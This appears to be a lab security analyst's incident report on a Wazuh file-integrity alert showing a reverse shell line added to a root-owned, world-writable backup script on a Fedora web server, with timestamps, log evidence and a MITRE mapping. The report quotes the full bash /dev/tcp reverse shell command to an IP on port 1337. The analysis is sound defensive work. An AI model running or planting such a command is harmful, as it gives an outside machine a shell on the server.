**Alert ID:** LAB-FIM-001  
**Severity:** Medium (Wazuh rule level; I recommend treating it as High because the added line is a reverse shell)  
**Analyst:** Hussein AL-Musaibeli  
**Title:** File Modified on web-server: Reverse Shell Added to backup.sh  
**SIEM:** Wazuh  
**wazuh.agent.name:** web-server

## 1. The 5 W's
**What:** Wazuh's File Integrity Monitoring (FIM) detected that the file `/opt/scripts/backup.sh` was changed. The file was almost empty before (1 byte). After the change (51 bytes), it contained this line:  
`/bin/bash -i >& /dev/tcp/192.168.142.245/1337 0>&1`  
This is a "reverse shell". If the script is run, the server will connect back to `192.168.142.245` on port `1337` and give that machine a command shell.  
**Who:** The file belongs to the `root` user (the administrator account on Linux). Wazuh did not record which user or program made the change (no user/process details in this event). The IP address in the added line is `192.168.142.245`.  
**When:** 2026-12-30 20:55:38 UTC (23:55:38 local time, +03:00). The alert was created one second later, at 20:55:39 UTC. The file's previous modified time was 20:55:22 UTC, so something touched the file 16 seconds earlier too.  
**Where:** Host `web-server` (`wazuh.agent.id=002`), Fedora Linux 43 Server Edition. File: `/opt/scripts/backup.sh`.  
**Why:** Someone changed a backup script so that running it would open a connection back to an external machine. The file also has loose permissions: `rw-rw-rw-` (0666), which means any user on the server can write to it. This is unsafe for a root-owned script and may have made the change easier. Wazuh shows the permissions were not changed by this event, so they were already set that way.

## 2. Analysis

**Attack pattern**: File tampering (reverse shell injected via bash `/dev/tcp` into a watched script).

**Outcome**: File modified; execution and outbound connection not confirmed.

**Contributing factor**: World-writable `root`-owned file (`0666` / `rw-rw-rw-`); unchanged prior to alert.

**Clues about the actor**: Hardcoded IP with port `1337` and rapid repeated edits suggest low-skill testing or lab activity; identity unconfirmed.

**MITRE ATT&CK**: T1565.001 - Stored Data Manipulation, TA0040 - Impact.

## 3. Log Evidence
**Wazuh Event ID:** 1fcdf0d0-9647-4f91-9364-26efffe85c57  
**Finding:** `.ds-wazuh-findings-v5-system-activity-000001` (doc `_id`: `8iLg_XEf0mMglAVD2AJU1g`)  
**Source Event:** `.ds-wazuh-events-v5-system-activity-000001` (doc `_id`: `GPYjgV7jFMWgzibgQu3dH7FZDiA`)  
**Rule ID:** c90baadd-1510-5657-bf72-000375cbcac8 ("File modified - /opt/scripts/backup.sh", Level: medium)  
**Log Location:** `/opt/scripts/backup.sh` (syscheck / FIM, `event.dataset=wazuh.fim`)  
**Wazuh Integration:** wazuh-fim  
**Wazuh Events** (raw timestamps in UTC):

1. `@timestamp=2026-12-30T20:55:39.726256333Z` | `event.created=2026-12-30T20:55:38.731Z` | `event.action=modified` | `event.outcome=success` | `event.changed_fields=file.size, file.mtime, file.hash.md5, file.hash.sha1, file.hash.sha256`

2. `file.path=/opt/scripts/backup.sh` | `file.owner=root` | `file.group=root` | `file.mode=rw-rw-rw-` | `file.size: 1 -> 51` | `file.mtime: 2026-12-30T20:55:22.000Z -> 2026-12-30T20:55:38.000Z`